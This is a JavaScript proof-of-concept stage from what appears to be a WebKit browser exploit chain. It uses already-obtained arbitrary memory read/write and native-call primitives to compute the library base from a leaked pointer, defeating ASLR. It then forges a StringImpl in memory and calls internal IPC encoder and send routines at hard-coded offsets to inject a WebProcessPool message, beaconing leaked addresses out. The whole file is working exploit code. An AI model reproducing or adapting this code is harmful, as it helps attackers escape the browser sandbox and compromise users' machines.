// probe512 — native bridge 0x6a3 WebProcessPool_HandleMessage.
// Sender 0x8829c0: conn=*(WP+0x20); 0x710dc0(enc,0x6a3,0); 0x708330(enc,&String);
// 0x71ad10(&UserData,enc); 0x70b210(conn,&enc,0,0).
// String wire: u32 len (0xffffffff=null), u8 is8Bit, chars.
// Build "ping" as an 8-bit StringImpl; UserData null.
const MSG = 0x6a3;
let S = 0, enc = 0, str = 0, sImpl = 0, sData = 0, ud = 0;
let base = 0n, WP = 0n, conn = 0n;
function u64at(a) { try { return BigInt.asUintN(64, read64(Number(a))); } catch (e) { return 0n; } }
function poc_prepare() {
  try {
    const t = native_context.targets;
    base = BigInt.asUintN(64, BigInt(t.ap)) - 0x3145ab0n;
    WP = u64at(base + 0x336e268n); conn = u64at(WP + 0x20n);
  } catch (e) { beacon('P512ERR', String(e)); }
  enc = malloc(0x240); for (let i = 0; i < 0x240; i++) write8(enc + i, 0);
  S = malloc(8); write64(S, BigInt(enc));
  // StringImpl "ping": +4 length, +8 data ptr, +0x10 flags bit2 (8-bit)
  sData = malloc(8);
  write8(sData + 0, 0x70); write8(sData + 1, 0x69); write8(sData + 2, 0x6e); write8(sData + 3, 0x67);
  sImpl = malloc(0x40); for (let i = 0; i < 0x40; i++) write8(sImpl + i, 0);
  write32(sImpl + 4, 4); write64(sImpl + 8, BigInt(sData)); write32(sImpl + 0x10, 4);
  str = malloc(8); write64(str, BigInt(sImpl));
  ud = malloc(8); write64(ud, 0n);
  globalThis.POC_ROUNDS = 4;
  globalThis.PROBE_OUTPUTS = [];
  beacon('P512R', `base=0x${base.toString(16)}|conn=0x${conn.toString(16)}|enc=0x${enc.toString(16)}`);
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  if (R === 0) return [{ address: Number(base) + 0x710dc0, args: [enc, MSG, 0, 0, 0, 0], tag: 'ctor' },
                       { address: Number(base) + 0x708330, args: [enc, str, 0, 0, 0, 0], tag: 'str' },
                       { address: Number(base) + 0x71ad10, args: [ud, enc, 0, 0, 0, 0], tag: 'ud' }, ER];
  if (R === 1) return [{ address: Number(base) + 0x70b210, args: [Number(conn), S, 0, 0, 0, 0], tag: 'send' }, ER];
  return [ER];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) { beacon('P512A', `ctor=${n(v[1])}|str=${n(v[2])}|ud=${n(v[3])}`); return false; }
  if (R === 1) { beacon('P512B', `send=${n(v[1])}`); return false; }
  if (R === 2) { let a = -1n; try { a = u64at(S); } catch (e) {} beacon('P512', `Sstar=0x${a.toString(16)}`); return false; }
  return false;
}
function poc_finish() {}
